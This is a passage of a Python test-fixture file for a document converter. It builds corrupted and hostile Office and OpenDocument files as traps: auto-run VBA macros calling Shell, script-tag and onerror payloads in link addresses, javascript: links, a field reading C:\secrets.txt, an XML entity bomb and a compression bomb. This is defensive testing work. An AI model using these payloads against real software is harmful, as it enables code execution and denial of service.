    parts["table"][parts["directory_first"]] = parts["directory_first"]


def stream_of_two_gigabytes(parts):
    at = parts["directory_first"] * parts["sector"] + 128 + 120
    parts["body"] = parts["body"][:at] + struct.pack("<I", 0x7FFFFFFF) + parts["body"][at + 4 :]


trap("truncated.xls", XLS[:-512],
     "An old workbook that lost its last few hundred bytes, as a download cut short does. They held the table that says which part of the file follows which, so nothing in it can be followed. Its name is still written in what is left, and it is refused as a damaged workbook.",
     "xls", node="fails", note=NOT_XLS, group=G)
trap("half-an-old-file.xls", XLS[: len(XLS) // 2],
     "The first half of an old workbook. The half that is gone held everything that said what the file was, and what is left is only the container any old Office file is kept in.",
     "unregistered", group="identity")
trap("sectors-in-a-circle.xls", filed(BOOK(), change=circle),
     "The table that says which sector follows which says the first is followed by itself. Followed without counting, that never ends.",
     "xls", node="fails", note=NOT_XLS, group=G)
trap("sector-past-the-end.xls", filed(BOOK(), change=past_the_end),
     "The table sends the workbook on to sector sixteen million, in a file of eleven.",
     "xls", node="fails", note=NOT_XLS, group=G)
trap("directory-in-a-circle.xls", filed(BOOK(), change=directory_in_a_circle),
     "The directory of streams is said to follow itself.",
     "xls", node="fails", note=NOT_XLS, group=G)
trap("stream-of-two-gigabytes.xls", filed(BOOK(), change=stream_of_two_gigabytes),
     "The directory says the workbook is two gigabytes long, in a file of a few thousand bytes. Nothing is set aside for it.",
     "xls", node="fails", note=NOT_XLS, group=G)
trap("locked-with-a-password.xls", filed(BOOK(before=X.rec(0x002F, struct.pack("<HHH", 1, 1, 1) + b"\0" * 48))),
     "An old workbook locked with a password. What follows the lock is scrambled, and is not guessed at.",
     "xls", node="fails", note="This workbook is locked with a password, and cannot be read without it", group=G)
trap("from-excel-95.xls", filed(BOOK(version=0x0500)),
     "A workbook in the form Excel used before 1997, which writes its text another way. It is told apart by the first thing it says.",
     "xls", node="fails", note="This workbook was saved by Excel 95 or earlier, in a form Omsett cannot read yet. Opening it in a spreadsheet program and saving it again will bring it up to date", group=G)
trap("record-longer-than-the-workbook.xls", filed(BOOK().replace(X.text_cell(0, 0, 0), b"\xfd\x00\xff\xff" + X.text_cell(0, 0, 0)[4:], 1)),
     "The first cell of the sheet gives its own length as sixty-five thousand bytes, which is more than the rest of the workbook.",
     "xls", node="fails", note=NOT_XLS, group=G)
trap("sheet-somewhere-else.xls", filed(BOOK(moved={"People": 0x7FFFFFF0})),
     "The list of sheets says the first sheet shown starts two gigabytes into a workbook of a few thousand bytes.",
     "xls", node="fails", note=NOT_XLS, group=G)
trap("cell-in-column-sixty-thousand.xls", filed(X.workbook([("People", X.PEOPLE + X.number(4, 60000, 1.0))], X.TEXTS)),
     "A cell in column sixty thousand, where a sheet of this kind has two hundred and fifty-six.",
     "xls", node="fails", note=NOT_XLS, group=G)
trap("one-cell-at-the-end-of-every-row.xls", filed(X.workbook([("Wide", b"".join(X.packed(row, 255, row) for row in range(40000)))], ["x"])),
     "Forty thousand rows with one cell each, in the last column. As a table every row is two hundred and fifty-six cells wide: ten million cells from half a megabyte.",
     "xls", node="fails", note=BOOK_TOO_BIG, group=G)

trap("text-broken-across-records.xls", filed(X.workbook(X.SHEETS, X.TEXTS, X.FORMATS, X.STYLES, hidden=("Secret",), share=X.shared(X.TEXTS, split_inside=(11, 3)))),
     "The text cells share is a list that may be broken anywhere to fit, even inside a word. This one breaks inside a word of two-byte letters, which is where a careless reader garbles it.",
     "xls", node="succeeds", group="unusual")
trap("more-text-than-there-is.xls", filed(X.workbook(X.SHEETS, X.TEXTS, X.FORMATS, X.STYLES, hidden=("Secret",), share=X.shared(X.TEXTS).replace(struct.pack("<II", len(X.TEXTS), len(X.TEXTS)), struct.pack("<II", 0xFFFFFFFF, 0xFFFFFFFF), 1))),
     "The list of shared text says it holds four billion pieces. It is read as far as there are bytes to bear that out, which is sixteen.",
     "xls", node="succeeds", group="unusual")
trap("chart-on-the-sheet.xls", filed(X.workbook([("People", X.bof(0x0020) + X.number(0, 0, 999.0) + X.rec(0x000A) + X.PEOPLE)], X.TEXTS, X.FORMATS, X.STYLES)),
     "A sheet with a chart drawn on it, which is a list of records inside the sheet's own. What is in the chart is not taken for cells.",
     "xls", node="succeeds", group="unusual", absent="999")
trap("neighbours-in-one-record.xls", filed(X.workbook([("Grid", X.text_cell(0, 0, 0) + X.text_cell(0, 1, 1) + X.text_cell(0, 2, 2) + X.several(1, 0, [1, 2, 3]) + X.several(2, 0, [-4, 5, 1073741]) + X.rec(0x0204, X.cell(3, 0) + X.words("written in the cell")))], ["a", "b", "c"])),
     "Numbers that sit side by side written as one record, as Excel writes them, and a piece of text written in its cell where it would usually be shared.",
     "xls", node="succeeds", group="unusual")
trap("days-counted-from-1904.xls", filed(BOOK(from1904=True)),
     "A workbook from an early Macintosh, which counts its days from 1904 and not from 1900. Its dates are four years and a day on from what the same numbers mean elsewhere.",
     "xls", node="succeeds", group="unusual")
trap("larger-sectors.xls", filed(BOOK(), sector=4096),
     "The same container cut into sectors of 4,096 bytes, as it may be, and as Excel never does.",
     "xls", node="succeeds", group="unusual")
trap("hidden-sheet-and-macros.xls", X.container([("Workbook", BOOK()), ("_VBA_PROJECT_CUR", b"Sub Auto_Open(): Shell \"" + SHELL.encode() + b"\": End Sub" + b"\0" * 64)], small=True),
     "An old workbook with a hidden sheet and a macro set to run when it is opened. The hidden sheet is not converted, and the macro is neither run nor carried anywhere.",
     "xls", node="succeeds", group=G, absent="not shown")
trap("old-workbook-named-as-new.xlsx", XLS,
     "A workbook from before 2007 with the name of a newer one. The two are nothing alike inside; it is read as what it is.",
     "xls", node="succeeds", mismatch=True, group="identity")
trap("words-named-as-a-workbook.xls", b"Workbook: the figures for March are in the other file.\n",
     "A sentence with an old workbook's name.",
     "unknown", group="identity")
trap("some-other-old-file.xls", X.container([("Contents", b"Not a workbook, a document or a presentation." + b"\0" * 64)]),
     "The container old Office files are kept in, holding something that is none of them.",
     "unregistered", group="identity")

# --- Word documents from before 2007: DOC ---------------------------------------------------------
# The same container as an old workbook, and inside it a document that is mostly directions:
# which stretches of the file are the text and in what order, and pages that say how each run
# of it is set. Every direction is a number that can point anywhere. And an old document keeps
# what its author took out, as a new one does: text struck through, text hidden.
import doc as W  # noqa: E402

G = "documents"
DOC = read("doc", "sample.doc")
NOT_DOC = "This file is not a valid DOC document"
TOO_LONG = "This document is too long to convert in a browser"
PLAIN = [W.para("A heading", style=1), W.para("One paragraph of an old document."), W.para("And another.")]


def text_past_the_end(parts):
    """The list of stretches says the text starts two gigabytes into the file."""
    at, size = parts["places"][33]
    struct.pack_into("<I", parts["table"], at + size - 6, 0x7FFFFFF0)


def two_billion_characters(parts):
    struct.pack_into("<I", parts["word"], 0x4C, 0x7FFFFFFF)


def settings_past_the_end(parts):
    """The list of pages of settings names page four million."""
    at, size = parts["places"][13]
    struct.pack_into("<I", parts["table"], at + size - 4, 0x003FFFFF)


def list_longer_than_its_stream(parts):
    at, _ = parts["places"][33]
    struct.pack_into("<I", parts["word"], 0x9A + 33 * 8 + 4, 0x7FFFFFFF)


trap("truncated.doc", DOC[:-512],
     "An old Word document that lost its last few hundred bytes. They held the table that says which part of the file follows which, so nothing in it can be followed; its name is still written in what is left, and it is refused as a damaged document.",
     "doc", node="fails", note=NOT_DOC, group=G)
trap("locked-with-a-password.doc", W.document(PLAIN, locked=True),
     "An old Word document locked with a password. Its text is scrambled, and is not guessed at.",
     "doc", node="fails", note="This document is locked with a password, and cannot be read without it", group=G)
trap("from-word-95.doc", W.document(PLAIN, version=0x0065),
     "A document in the form Word used before 1997, which keeps its text and its tables another way.",
     "doc", node="fails", note="This document was saved by Word 95 or earlier, in a form Omsett cannot read yet. Opening it in a word processor and saving it again will bring it up to date", group=G)
trap("text-two-gigabytes-in.doc", W.document(PLAIN, change=text_past_the_end),
     "The list of where the text is says it starts two gigabytes into a file of a few thousand bytes.",
     "doc", node="fails", note=NOT_DOC, group=G)
trap("two-billion-characters.doc", W.document(PLAIN, change=two_billion_characters),
     "A document that says it is two billion characters long. Nothing is set aside for them: the count is refused as it stands.",
     "doc", node="fails", note=TOO_LONG, group=G)
trap("settings-on-page-four-million.doc", W.document(PLAIN, change=settings_past_the_end),
     "How each paragraph is set is kept on numbered pages of the file. This document sends the reader to page four million.",
     "doc", node="fails", note=NOT_DOC, group=G)
trap("list-longer-than-its-stream.doc", W.document(PLAIN, change=list_longer_than_its_stream),
     "The list of where the text is says that it is itself two gigabytes long.",
     "doc", node="fails", note=NOT_DOC, group=G)
trap("instruction-that-never-ends.doc", W.document([W.para("\x13 INCLUDETEXT \"C:\\\\secrets.txt\" and then everything else in the document"), W.para("is taken for part of the instruction.")]),
     "Word keeps instructions in the text, between a mark that opens one and a mark that closes it. This one is never closed, so all that follows is instruction and none of it is text.",
     "doc", node="fails", note="This document has no text in it", group=G)
trap("a-hundred-instructions-deep.doc", W.document([W.para("\x13" * 100 + "x" + "\x15" * 100), W.para("After them.")]),
     "A hundred instructions, each inside the last. Sixty-four is deeper than any document goes.",
     "doc", node="fails", note=NOT_DOC, group=G)

trap("text-in-two-places.doc", W.document(W.SAMPLE, split=120),
     "A document saved quickly, as Word once did to save time: the end of the text is stored before the beginning, and a list says which comes first. Read in the order of the list, it is the document; read in the order of the file, it is nonsense.",
     "doc", node="succeeds", group="unusual")
trap("two-bytes-to-every-letter.doc", W.document(PLAIN, wide=True),
     "A document in plain English stored two bytes to a letter, as Word stores any text once it holds a letter that needs it.",
     "doc", node="succeeds", group="unusual")
trap("what-the-author-struck-out.doc", W.document([W.para("The offer is ", W.run("one million", W.STRUCK), "two million.")]),
     "A document with changes tracked. The figure that was struck out is still in the file, and is not carried across.",
     "doc", node="succeeds", group=G, absent="one million")
trap("what-the-author-hid.doc", W.document([W.para("Minutes of the meeting.", W.run(" Do not circulate the paragraph about pay.", W.HIDDEN))]),
     "A document with hidden text, which Word does not show or print unless asked. It is not carried across.",
     "doc", node="succeeds", group=G, absent="circulate")
trap("link-that-is-code.doc", W.document([W.para("Please ", W.link("read the report", "javascript:" + MARK), " today.")]),
     "A link whose address is a line of code. The words of the link are kept; the address is not.",
     "doc", node="succeeds", group=G, absent="javascript:")
trap("link-with-tags-in-its-address.doc", W.document([W.para("See ", W.link("the page", "https://example.com/a b script>alert(1)</script img src=x onerror=alert(1)"), ".")]),
     "A link whose address has spaces in it, and between them the names of tags. A reader that kept the address among the names of the tags it was writing, and cut that list at its spaces, would write each piece as a tag of its own.",
     "doc", node="succeeds", group=G, absent="<script")
trap("macro-in-an-old-document.doc", W.document(PLAIN, extra=[("_VBA_PROJECT", b"Sub AutoOpen(): Shell \"" + SHELL.encode() + b"\": End Sub" + b"\0" * 64)]),
     "An old Word document with a macro set to run when it is opened, which is how such documents were used to attack people for twenty years. The macro is neither run nor carried anywhere.",
     "doc", node="succeeds", group=G, absent="AutoOpen")
trap("old-document-named-as-new.docx", DOC,
     "A Word document from before 2007 with the name of a newer one. It is read as what it is.",
     "doc", node="succeeds", mismatch=True, group="identity")

# --- PowerPoint presentations from before 2007: PPT ------------------------------------------------
# The same container again, and inside it a row of records, each a type and a length, some
# holding others. Which record is which slide is said by a directory, and a file saved many
# times keeps a directory for each save, each pointing to the one before: every one of those is
# a number that can point anywhere, or back at itself. And a presentation keeps what its
# presenter kept from the audience: speaker notes, hidden slides, shapes hidden in the editor,
# and the words of a slide as an earlier save left them.
import ppt as P  # noqa: E402

G = "slides"
PPT = read("ppt", "sample.ppt")
NOT_PPT = "This file is not a valid PPT presentation"
PPT_TOO_BIG = "This presentation is too large to convert in a browser"


def one_slide(words="One slide of an old presentation.", title="A title", hidden=False, extra=()):
    def make(deck):
        return ([P.shape(1025, placeholder=P.P_TITLE, textbox=P.ref(0)), P.shape(1026, placeholder=P.P_BODY, textbox=P.ref(1)), *extra],
                [P.text(deck, P.TITLE, [P.para(title)]), P.text(deck, P.BODY, [P.para(words)])], hidden)
    return make


PLAIN_DECK = [one_slide()]


def edit_field(offset):
    """Change a number in the record that says where the last save's directory is."""
    def change(value):
        def apply(parts):
            struct.pack_into("<I", parts["stream"], parts["edit"] + 8 + offset, value(parts))
        return apply
    return change


def directory_of(parts):
    return struct.unpack_from("<I", parts["stream"], parts["edit"] + 8 + 12)[0]


def slide_past_the_end(parts):
    """The directory says the first slide is two gigabytes into the stream."""
    struct.pack_into("<I", parts["stream"], directory_of(parts) + 8 + 8, 0x7FFFFF00)


def document_longer_than_the_file(parts):
    struct.pack_into("<I", parts["stream"], 4, 0x7FFFFFF0)


def one_slide_named_twice(parts):
    """The list of slides names the first slide again, in place of the second."""
    head = struct.pack("<HHI", 0, 0x03F3, 20)
    first = parts["stream"].find(head)
    second = parts["stream"].find(head, first + 1)
    struct.pack_into("<I", parts["stream"], second + 8, struct.unpack_from("<I", parts["stream"], first + 8)[0])


def deep(depth):
    def make(deck):
        inner = P.shape(1100, textbox=P.text(deck, P.OTHER, [P.para("At the bottom.")]))
        for n in range(depth):
            inner = P.group(1200 + n, [inner])
        return ([P.shape(1025, placeholder=P.P_TITLE, textbox=P.ref(0)), inner], [P.text(deck, P.TITLE, [P.para("Groups")])], False)
    return make


def slanting_table(deck):
    """A table of four hundred cells, each in a row and a column of its own: 160,000 places."""
    cells = [P.shape(1100 + n, anchor=(n * 10, n * 10, n * 10 + 10, n * 10 + 10), textbox=P.text(deck, P.OTHER, [P.para("x")])) for n in range(400)]
    return ([P.shape(1025, placeholder=P.P_TITLE, textbox=P.ref(0)), P.group(1099, cells, table=True)], [P.text(deck, P.TITLE, [P.para("A table")])], False)


def picture_slide(alt):
    def make(deck):
        return ([P.shape(1025, placeholder=P.P_TITLE, textbox=P.ref(0)), P.shape(1026, kind=75, props=[(0x4104, 1)], alt=alt)],
                [P.text(deck, P.TITLE, [P.para("A chart")])], False)
    return make


def linked(address):
    def make(deck):
        return ([P.shape(1025, placeholder=P.P_TITLE, textbox=P.ref(0)), P.shape(1026, placeholder=P.P_BODY, textbox=P.ref(1))],
                [P.text(deck, P.TITLE, [P.para("Links")]), P.text(deck, P.BODY, [P.para("Please ", P.run("read the report", link=address), " today.")])], False)
    return make


trap("truncated.ppt", PPT[:-512],
     "An old PowerPoint file that lost its last few hundred bytes, and with them the table that says which part of the file follows which. Its name is still written in what is left, and it is refused as a damaged presentation.",
     "ppt", node="fails", note=NOT_PPT, group=G)
trap("locked-with-a-password.ppt", P.presentation(PLAIN_DECK, locked=True),
     "An old presentation locked with a password. Its slides are scrambled, and are not guessed at.",
     "ppt", node="fails", note="This presentation is locked with a password, and cannot be read without it", group=G)
trap("from-powerpoint-95.ppt", P.presentation(PLAIN_DECK, version=0x03F3),
     "A presentation that says it was saved in the form PowerPoint used before 1997, which keeps its slides another way.",
     "ppt", node="fails", note="This presentation was saved by PowerPoint 95 or earlier, in a form Omsett cannot read yet. Opening it in a presentation program and saving it again will bring it up to date", group=G)
trap("saves-in-a-circle.ppt", P.presentation(PLAIN_DECK, change=edit_field(8)(lambda parts: parts["edit"])),
     "Each save of a presentation says where the save before it is. This one says the save before it is itself: followed without care, that never ends.",
     "ppt", node="fails", note=NOT_PPT, group=G)
trap("directory-two-gigabytes-in.ppt", P.presentation(PLAIN_DECK, change=edit_field(12)(lambda parts: 0x7FFFFFF0)),
     "The directory that says where each slide is, said to be two gigabytes into a file of a few thousand bytes.",
     "ppt", node="fails", note=NOT_PPT, group=G)
trap("slide-two-gigabytes-in.ppt", P.presentation(PLAIN_DECK, change=slide_past_the_end),
     "A directory that sends the reader two gigabytes into the file for the first slide.",
     "ppt", node="fails", note=NOT_PPT, group=G)
trap("record-longer-than-the-file.ppt", P.presentation(PLAIN_DECK, change=document_longer_than_the_file),
     "The record that holds the whole presentation says it is two gigabytes long.",
     "ppt", node="fails", note=NOT_PPT, group=G)
trap("one-slide-named-twice.ppt", P.presentation([one_slide(), one_slide("A second slide.")], change=one_slide_named_twice),
     "The list of slides names one slide twice. A slide is shown once; a list that names one again and again is asking for it to be read again and again.",
     "ppt", node="fails", note=NOT_PPT, group=G)
trap("groups-two-hundred-deep.ppt", P.presentation([deep(200)]),
     "A group of shapes inside a group of shapes, two hundred times over.",
     "ppt", node="fails", note=NOT_PPT, group=G)
trap("table-drawn-on-a-slant.ppt", P.presentation([slanting_table]),
     "A table is kept as boxes, each set where its cell is. Here four hundred boxes each sit in a row and a column of their own, a table of 160,000 cells. It is refused before any is set aside.",
     "ppt", node="fails", note=PPT_TOO_BIG, group=G)
trap("every-slide-hidden.ppt", P.presentation([one_slide(hidden=True), one_slide("Another.", hidden=True)]),
     "A presentation whose every slide is marked not to be shown. Nothing of it was meant for the audience, so there is nothing to convert.",
     "ppt", node="fails", note="This presentation has no text in it to convert", group=G)

def every_letter_its_own_way(deck):
    """Forty thousand letters, each a run of its own, under four thousand links that each cover them all."""
    runs = [P.run("x", P.BOLD if n % 2 else 0) for n in range(40000)]
    words = P.text(deck, P.OTHER, [P.para(*runs)])
    cover = deck.link("https://example.com/")
    extra = b"".join(P.box(0x0FF2, P.rec(0x0FF3, struct.pack("<IIBBBBB3x", 0, cover, 4, 0, 0, 0, 8))) + P.rec(0x0FDF, struct.pack("<II", 0, 40000)) for _ in range(4000))
    return ([P.shape(1025, placeholder=P.P_TITLE, textbox=P.ref(0)), P.shape(1026, textbox=words + extra)], [P.text(deck, P.TITLE, [P.para("Runs")])], False)


trap("every-letter-set-its-own-way.ppt", P.presentation([every_letter_its_own_way]),
     "Forty thousand letters, each set differently from the one before, under four thousand links that each cover all of them. A reader that looked up every letter in every run and every link would do some hundreds of millions of steps; this one reads it in one pass.",
     "ppt", node="succeeds", group=G)
def hidden_placeholder(deck):
    return ([P.shape(1025, placeholder=P.P_TITLE, textbox=P.ref(0)), P.shape(1026, placeholder=P.P_BODY, textbox=P.ref(1), props=[(0x03BF, 0x00020002)])],
            [P.text(deck, P.TITLE, [P.para("A title")]), P.text(deck, P.BODY, [P.para("Redundancies in March")])], False)


def hidden_group(deck):
    inside = P.shape(1101, textbox=P.text(deck, P.OTHER, [P.para("Redundancies in March")]))
    own = P.rec(0xF009, b"\0" * 16, 0, 1) + P.rec(0xF00A, struct.pack("<II", 1100, 0x201), 0, 2) + P.properties([(0x03BF, 0x00000002)])
    return ([P.shape(1025, placeholder=P.P_TITLE, textbox=P.ref(0)), P.box(0xF003, P.box(0xF004, own), inside)], [P.text(deck, P.TITLE, [P.para("A title")])], False)


def letters_under_a_long_link(deck):
    """Twenty thousand letters, each set differently from the last, under one link of 64,000 letters."""
    address = "https://x.example/" + "a" * 64000
    words = P.text(deck, P.OTHER, [P.para(*[P.run("x", P.BOLD if n % 2 else 0, link=address if n == 0 else None) for n in range(20000)])])
    cover = deck.link(address)
    words += P.box(0x0FF2, P.rec(0x0FF3, struct.pack("<IIBBBBB3x", 0, cover, 4, 0, 0, 0, 8))) + P.rec(0x0FDF, struct.pack("<II", 0, 20000))
    return ([P.shape(1025, placeholder=P.P_TITLE, textbox=P.ref(0)), P.shape(1026, textbox=words)], [P.text(deck, P.TITLE, [P.para("A link")])], False)


def every_name_one_slide(parts):
    """A directory in which two thousand numbers all name the first slide's place."""
    at = parts["objects"][2]
    entries = struct.pack("<I", 2 | (2000 << 20)) + struct.pack("<I", at) * 2000
    directory = len(parts["stream"])
    parts["stream"].extend(P.rec(0x1772, entries))
    struct.pack_into("<I", parts["stream"], parts["edit"] + 8 + 12, directory)


def many_names(deck):
    return ([P.shape(1025, placeholder=P.P_TITLE, textbox=P.ref(0))], [P.text(deck, P.TITLE, [P.para("Once")])], False)


trap("placeholder-hidden-in-the-editor.ppt", P.presentation([hidden_placeholder]),
     "A slide whose body is hidden in the editor. Its words are kept in the list beside the slides, where a reader that missed the hidden shape would find them as words no shape showed. They are not carried across.",
     "ppt", node="succeeds", group=G, absent="Redundancies")
trap("group-hidden-in-the-editor.ppt", P.presentation([hidden_group]),
     "A group of shapes hidden in the editor, and inside it a box of text that is not hidden itself. Hiding the group hides what it holds.",
     "ppt", node="succeeds", group=G, absent="Redundancies")
trap("letters-under-a-long-link.ppt", P.presentation([letters_under_a_long_link]),
     "Twenty thousand letters, each set differently from the one before, under one link with an address of 64,000 letters. Written a link to a letter, that is more than a billion characters. The address is longer than any page's, and is not made a link.",
     "ppt", node="succeeds", group=G)
trap("one-slide-under-two-thousand-names.ppt", P.presentation([many_names, many_names], change=every_name_one_slide),
     "A directory that gives two thousand numbers to one slide's place, and a list of slides that names two of them. Each looks like a slide of its own; read as many, a large slide is read again and again.",
     "ppt", node="fails", note=NOT_PPT, group=G)
trap("title-that-looks-like-markup.ppt", P.presentation([one_slide(title="Q&A <now> & then")], title=b"PowerPoint Presentation"),
     "A presentation whose title is the first slide's, and that title has an ampersand and angle brackets in it. They are words, and are written once as words.",
     "ppt", node="succeeds", group="unusual")
trap("hidden-slide.ppt", P.presentation([one_slide(), one_slide("The figures from before the audit.", title="Not for the board", hidden=True)]),
     "A presentation with a slide marked not to be shown. It is not carried across.",
     "ppt", node="succeeds", group=G, absent="before the audit")
trap("speaker-notes.ppt", P.presentation(PLAIN_DECK, notes_text="Do not mention the layoffs until asked."),
     "A presentation with speaker notes, which the presenter reads and the audience does not. They are not carried across.",
     "ppt", node="succeeds", group=G, absent="layoffs")
trap("shape-hidden-in-the-editor.ppt", P.presentation([one_slide(extra=[P.shape(1030, textbox=P.text(P.Deck(), P.OTHER, [P.para("Draft figure, unchecked")]), props=[(0x03BF, 0x00020002)])])]),
     "A slide with a box of text hidden in the editor, which PowerPoint does not show. It is not carried across.",
     "ppt", node="succeeds", group=G, absent="unchecked")
trap("earlier-save-still-in-the-file.ppt", P.presentation(PLAIN_DECK, earlier=([P.shape(1025, textbox=P.text(P.Deck(), P.OTHER, [P.para("The price was four million.")]))], False)),
     "PowerPoint once saved quickly by adding what had changed to the end of the file and leaving the rest. A slide as an earlier save left it is still in this file, replaced by a later save. Only the later one is read.",
     "ppt", node="succeeds", group=G, absent="four million")
trap("slides-stored-out-of-order.ppt", P.presentation([one_slide(title="First"), one_slide(title="Second"), one_slide(title="Third")], stored=[2, 1]),
     "The slides are written in the file in another order than they are shown. The list of slides decides, not where each happens to be.",
     "ppt", node="succeeds", group="unusual")
trap("link-that-is-code.ppt", P.presentation([linked("javascript:" + MARK)]),
     "A link whose address is a line of code. The words of the link are kept; the address is not.",
     "ppt", node="succeeds", group=G, absent="javascript:")
trap("picture-that-is-a-script.ppt", P.presentation([picture_slide("A chart of the year")], pictures=[b"<script>" + MARK.encode() + b"</script>" + b" " * 64]),
     "A picture that says it is a PNG and is a script. It is not put on the page; its description is.",
     "ppt", node="succeeds", group=G, absent="omsett_canary")
trap("macro-in-an-old-presentation.ppt", P.presentation(PLAIN_DECK, extra=[("_VBA_PROJECT", b"Sub Auto_Open(): Shell \"" + SHELL.encode() + b"\": End Sub" + b"\0" * 64)]),
     "An old presentation with a macro set to run when it is opened. The macro is neither run nor carried anywhere.",
     "ppt", node="succeeds", group=G, absent="Auto_Open")
trap("old-presentation-named-as-new.pptx", PPT,
     "A PowerPoint file from before 2007 with the name of a newer one. It is read as what it is.",
     "ppt", node="succeeds", mismatch=True, group="identity")

# --- Office files with macros, and templates: DOCM, DOTX, PPTM, PPSX, XLSM and the rest ------------
# Each is its family's package under another label: the same parts, with one line of the list
# of what the package holds saying "with macros", "a template" or "a slide show". They are read
# as the family is. A macro is a program; it is never run and never carried across.
MAIN = {
    "docx": "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml",
    "pptx": "application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml",
    "xlsx": "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml",
}
MACRO = b"Attribute VB_Name = \"ThisDocument\"\r\nSub AutoOpen(): Shell \"" + SHELL.encode() + b"\": End Sub\r\n"


def labelled(family, label, folder=None):
    """The family's sample, saying it is something else, with a macro project in `folder` if one is given."""
    parts = {"docx": doc_parts, "pptx": deck_parts, "xlsx": book_parts}[family]()
    types = parts["[Content_Types].xml"].decode()
    assert MAIN[family] in types, family
    types = types.replace(MAIN[family], label)
    if folder:
        types = types.replace("</Types>", '<Override PartName="/%s/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/></Types>' % folder)
        parts["%s/vbaProject.bin" % folder] = MACRO
    parts["[Content_Types].xml"] = types.encode()
    out = _io.BytesIO()
    with _zipfile.ZipFile(out, "w", _zipfile.ZIP_DEFLATED) as z:
        for name, body in parts.items():
            info = _zipfile.ZipInfo(name, (2026, 11, 26, 12, 0, 0))
            info.compress_type = _zipfile.ZIP_DEFLATED
            z.writestr(info, body)
    return out.getvalue()


VARIANTS = [
    ("with-a-macro.docm", "docx", "application/vnd.ms-word.document.macroEnabled.main+xml", "word",
     "A Word document saved with macros, and a macro in it set to run when it is opened. It is read as a Word document; the macro is neither run nor carried across."),
    ("a-template.dotx", "docx", "application/vnd.openxmlformats-officedocument.wordprocessingml.template.main+xml", None,
     "A Word template. It is a Word document that opens as a new one, and is read as one."),
    ("a-template-with-a-macro.dotm", "docx", "application/vnd.ms-word.template.macroEnabledTemplate.main+xml", "word",
     "A Word template saved with macros. The macro is neither run nor carried across."),
    ("with-a-macro.pptm", "pptx", "application/vnd.ms-powerpoint.presentation.macroEnabled.main+xml", "ppt",
     "A presentation saved with macros, and a macro in it. It is read as a presentation; the macro is neither run nor carried across."),
    ("a-slide-show.ppsx", "pptx", "application/vnd.openxmlformats-officedocument.presentationml.slideshow.main+xml", None,
     "A presentation saved to open straight into the slide show. It is read as a presentation."),
    ("a-slide-show-with-a-macro.ppsm", "pptx", "application/vnd.ms-powerpoint.slideshow.macroEnabled.main+xml", "ppt",
     "A slide show saved with macros. The macro is neither run nor carried across."),
    ("a-template.potx", "pptx", "application/vnd.openxmlformats-officedocument.presentationml.template.main+xml", None,
     "A presentation template, read as a presentation."),
    ("a-template-with-a-macro.potm", "pptx", "application/vnd.ms-powerpoint.template.macroEnabled.main+xml", "ppt",
     "A presentation template saved with macros. The macro is neither run nor carried across."),
    ("with-a-macro.xlsm", "xlsx", "application/vnd.ms-excel.sheet.macroEnabled.main+xml", "xl",
     "A workbook saved with macros, and a macro in it set to run when it is opened. It is read as a workbook; the macro is neither run nor carried across."),
    ("a-template.xltx", "xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.template.main+xml", None,
     "A workbook template, read as a workbook."),
    ("a-template-with-a-macro.xltm", "xlsx", "application/vnd.ms-excel.template.macroEnabled.main+xml", "xl",
     "A workbook template saved with macros. The macro is neither run nor carried across."),
]
for name, family, label, folder, why in VARIANTS:
    trap(name, labelled(family, label, folder), why, family, node="succeeds", group={"docx": "documents", "pptx": "slides", "xlsx": "workbooks"}[family], absent="AutoOpen" if folder else None)
trap("presentation-with-a-macro-named-as-a-document.docm", labelled("pptx", VARIANTS[3][2], "ppt"),
     "A presentation saved with macros, with the name of a Word document saved with macros. It is read as what it is.",
     "pptx", node="succeeds", mismatch=True, group="identity", absent="AutoOpen")

# --- OpenDocument text: ODT -----------------------------------------------------------------------
# A ZIP of XML like a DOCX, with XML's bombs and a ZIP's. Its styles say which words are hidden
# and which are bold, and a style may take from another, which may take from the first. What
# the author took out is kept apart (tracked changes) or beside the text (comments, hidden
# sections, hidden paragraphs), and must stay out.
import odt as O  # noqa: E402

G = "documents"
ODT = read("odt", "sample.odt")
NOT_ODT = "This file is not a valid ODT document"
ODT_PLAIN = O.h("A heading", 1) + O.p("One paragraph of an open document.")

trap("truncated.odt", ODT[: len(ODT) // 2],
     "An OpenDocument text cut off half-way. Its type is still at the front, and it is refused as a damaged document.",
     "odt", node="fails", note=NOT_ODT, group=G)
trap("locked-with-a-password.odt", O.document(ODT_PLAIN, encrypted=True),
     "An OpenDocument text saved with a password. Its parts are scrambled, and are not guessed at.",
     "odt", node="fails", note="This document is locked with a password, and cannot be read without it", group=G)
BOMB = '<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;"><!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;"><!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">]>'
trap("shorthand-after-a-long-comment.odt", O.document(ODT_PLAIN, prolog="<!--" + "x" * 5000 + '-->' + '<!DOCTYPE office:document-content [<!ENTITY s "words from nowhere">]>'),
     "A document whose text part declares shorthand of its own after a comment five thousand letters long, past where the first check looked.",
     "odt", node="fails", note=NOT_ODT, group=G)
trap("entity-bomb.odt", O.document(O.p("&lol4;"), prolog=BOMB),
     'The "billion laughs" in the text of an open document.',
     "odt", node="fails", note=NOT_ODT, group=G)
trap("bomb-inside.odt", O.document(O.p("x") + " " * (300 * 1024 * 1024)),
     "An open document whose text part is three hundred megabytes of spaces, packed small.",
     "odt", node="fails", note="This document is too large to convert in a browser", group=G)
trap("spans-two-hundred-deep.odt", O.document(O.p('<text:span text:style-name="T1">' * 200 + "deep" + "</text:span>" * 200)),
     "A run of words inside a run inside a run, two hundred times over.",
     "odt", node="fails", note=NOT_ODT, group=G)
trap("styles-in-a-circle.odt", O.document(O.p(O.span("Bold, or not?", "A")), automatic=O.AUTOMATIC + '<style:style style:name="A" style:family="text" style:parent-style-name="B"/><style:style style:name="B" style:family="text" style:parent-style-name="A"/>'),
     "Two styles, each taking what it does not say from the other. Followed without care, that never ends.",
     "odt", node="succeeds", group="unusual")
trap("a-billion-spaces.odt", O.document(O.p('Before<text:s text:c="1000000000"/>after.')),
     "A mark that says a billion spaces stand in one place. A hundred are written.",
     "odt", node="succeeds", group=G)
